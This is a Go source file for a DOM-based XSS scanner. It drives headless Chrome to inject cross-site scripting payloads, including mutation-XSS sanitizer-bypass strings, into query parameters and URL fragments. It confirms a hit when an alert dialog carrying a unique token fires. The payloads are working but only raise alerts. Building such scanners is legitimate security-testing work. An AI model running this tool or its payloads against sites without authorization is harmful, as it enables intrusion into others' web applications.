package webvuln

import (
	"context"
	"fmt"
	"math/rand"
	"net/url"
	"strings"
	"sync"
	"time"

	"github.com/chromedp/cdproto/network"
	"github.com/chromedp/cdproto/page"
	"github.com/chromedp/chromedp"

	"the_almighty/internal/browser"
	"the_almighty/internal/httpengine"
	"the_almighty/internal/logger"
	"the_almighty/internal/types"
)

// domXSSScanner renders each target in headless Chrome (shared pool) and confirms
// XSS by actual JavaScript execution — it listens for the alert/confirm/prompt
// dialog fired by the payload. Catches DOM-based XSS (client-side sinks like
// location.hash → innerHTML) and XSS in JS-rendered / SPA pages.
// Execution-confirmed ⇒ effectively zero false positives.
type domXSSScanner struct{}

func NewDOMXSSScanner() Scanner       { return &domXSSScanner{} }
func (s *domXSSScanner) Name() string { return "dom_xss" }

// %s is replaced by a unique token so we only count OUR alert, not the site's.
var domQueryTemplates = []string{
	`<img src=x onerror=alert('%s')>`,
	`<svg onload=alert('%s')>`,
	`"><img src=x onerror=alert('%s')>`,
	`</script><script>alert('%s')</script>`,
	`'-alert('%s')-'`,
	// Mutation XSS (mXSS): payloads that are inert as text but execute after the
	// browser re-parses them (innerHTML round-trip / sanitizer mutation).
	`<noscript><p title="</noscript><img src=x onerror=alert('%s')>">`,
	`<listing>&lt;img src=x onerror=alert('%s')&gt;</listing>`,
	`<table><caption><svg/onload=alert('%s')></caption></table>`,
	`<xmp><img src=x onerror=alert('%s')></xmp>`,
	`<svg></p><style><a id="</style><img src=x onerror=alert('%s')>"></svg>`,
	`<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert('%s')>`,
}

// Fragment payloads target DOM sinks that read location.hash / location.href.
var domHashTemplates = []string{
	`<img src=x onerror=alert('%s')>`,
	`<svg/onload=alert('%s')>`,
}

func domAuthAction(auth map[string]string) chromedp.Action {
	return chromedp.ActionFunc(func(c context.Context) error {
		if len(auth) == 0 {
			return nil
		}
		if err := network.Enable().Do(c); err != nil {
			return err
		}
		h := network.Headers{}
		for k, v := range auth {
			h[k] = v
		}
		return network.SetExtraHTTPHeaders(h).Do(c)
	})
}

func (s *domXSSScanner) Scan(ctx context.Context, endpoints []string) []types.Finding {
	if !browser.Available() {
		logger.Warn("dom_xss: headless Chrome unavailable — skipping DOM XSS scan")
		return nil
	}

	var findings []types.Finding
	var mu sync.Mutex
	var wg sync.WaitGroup
	sem := make(chan struct{}, 4)
	report := func(f types.Finding) { mu.Lock(); findings = append(findings, f); mu.Unlock() }
	auth := httpengine.AuthFromContext(ctx)

	for _, ep := range endpoints {
		u, err := url.Parse(ep)
		if err != nil {
			continue
		}

		for param := range u.Query() {
			wg.Add(1)
			sem <- struct{}{}
			go func(endpoint string, u *url.URL, param string) {
				defer wg.Done()
				defer func() { <-sem }()
				for _, tmpl := range domQueryTemplates {
					token := domToken()
					navURL := buildFuzzedURL(u, param, fmt.Sprintf(tmpl, token))
					if runHeadlessXSS(ctx, navURL, token, auth) {
						report(types.Finding{Type: "dom_xss", Value: endpoint, Meta: map[string]any{
							"parameter": param, "surface": "query", "payload": fmt.Sprintf(tmpl, token),
							"type": "execution-confirmed", "severity": "high",
							"note": "JavaScript executed in headless browser — XSS confirmed",
						}})
						logger.Info("webvuln: DOM XSS confirmed at %s param=%s", endpoint, param)
						return
					}
				}
			}(ep, u, param)
		}

		wg.Add(1)
		sem <- struct{}{}
		go func(endpoint string) {
			defer wg.Done()
			defer func() { <-sem }()
			for _, tmpl := range domHashTemplates {
				token := domToken()
				navURL := endpoint + "#" + fmt.Sprintf(tmpl, token)
				if runHeadlessXSS(ctx, navURL, token, auth) {
					report(types.Finding{Type: "dom_xss", Value: endpoint, Meta: map[string]any{
						"parameter": "#fragment", "surface": "hash", "payload": fmt.Sprintf(tmpl, token),
						"type": "execution-confirmed", "severity": "high",
						"note": "location.hash sink executed payload — DOM-based XSS confirmed",
					}})
					logger.Info("webvuln: DOM XSS (hash) confirmed at %s", endpoint)
					return
				}
			}
		}(ep)
	}

	wg.Wait()
	return findings
}

// runHeadlessXSS borrows a pooled tab, navigates to navURL, and returns true if a
// dialog carrying our unique token fires — i.e. the payload's JS executed.
func runHeadlessXSS(ctx context.Context, navURL, token string, auth map[string]string) bool {
	hit := false
	_ = browser.WithTab(ctx, 12*time.Second, func(runCtx context.Context) error {
		hitCh := make(chan struct{}, 1)
		chromedp.ListenTarget(runCtx, func(ev interface{}) {
			if d, ok := ev.(*page.EventJavascriptDialogOpening); ok {
				if strings.Contains(d.Message, token) {
					select {
					case hitCh <- struct{}{}:
					default:
					}
				}
				go func() { _ = chromedp.Run(runCtx, page.HandleJavaScriptDialog(false)) }()
			}
		})
		_ = chromedp.Run(runCtx,
			domAuthAction(auth),
			page.Enable(),
			chromedp.Navigate(navURL),
			chromedp.Sleep(1500*time.Millisecond),
		)
		select {
		case <-hitCh:
			hit = true
		default:
		}
		return nil
	})
	return hit
}

func domToken() string {
	const charset = "abcdefghijklmnopqrstuvwxyz0123456789"
	b := make([]byte, 10)
	for i := range b {
		b[i] = charset[rand.Intn(len(charset))]
	}
	return "domxss" + string(b)
}
